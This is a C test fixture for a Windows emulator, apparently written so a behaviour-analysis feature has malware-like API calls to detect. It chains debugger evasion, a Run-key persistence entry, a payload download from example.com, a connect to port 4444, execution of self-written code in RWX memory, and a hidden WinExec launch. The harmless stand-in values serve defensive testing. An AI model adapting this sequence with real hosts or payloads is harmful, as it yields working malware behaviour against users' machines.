// Test fixture for the Windows emulation: exercises the API patterns the behavior summary
// reports. Every value is harmless (example.com, 127.0.0.1, calc.exe, a path that does not
// exist), and the program is only ever run inside x64emu by the test suite.
#include <winsock2.h>
#include <windows.h>
#include <urlmon.h>
#include <stdio.h>
#include <string.h>

typedef UINT(WINAPI* WinExecFn)(LPCSTR, UINT);

int main(void) {
    if (IsDebuggerPresent()) return 1;

    HANDLE mutex = CreateMutexA(NULL, FALSE, "Global\\x64emu-test-mutex");
    if (GetLastError() == ERROR_ALREADY_EXISTS) return 2;

    HKEY key;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &key) == 0) {
        const char* path = "C:\\Users\\Public\\x64emu-test.exe";
        RegSetValueExA(key, "x64emuTest", 0, REG_SZ, (const BYTE*)path, (DWORD)strlen(path) + 1);
        RegCloseKey(key);
    }

    URLDownloadToFileA(NULL, "http://example.com/payload.bin", "C:\\Users\\Public\\payload.bin", 0, NULL);

    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);
    SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(4444);
    addr.sin_addr.s_addr = inet_addr("127.0.0.1");
    connect(s, (struct sockaddr*)&addr, sizeof addr);
    closesocket(s);

    // self-generated code: mov eax, 42; ret
    unsigned char* code = VirtualAlloc(NULL, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    const unsigned char body[] = {0xb8, 0x2a, 0x00, 0x00, 0x00, 0xc3};
    memcpy(code, body, sizeof body);
    int answer = ((int (*)(void))code)();

    WinExecFn run = (WinExecFn)GetProcAddress(GetModuleHandleA("kernel32.dll"), "WinExec");
    run("calc.exe", SW_HIDE);

    printf("answer=%d\n", answer);
    CloseHandle(mutex);
    return answer == 42 ? 0 : 3;
}
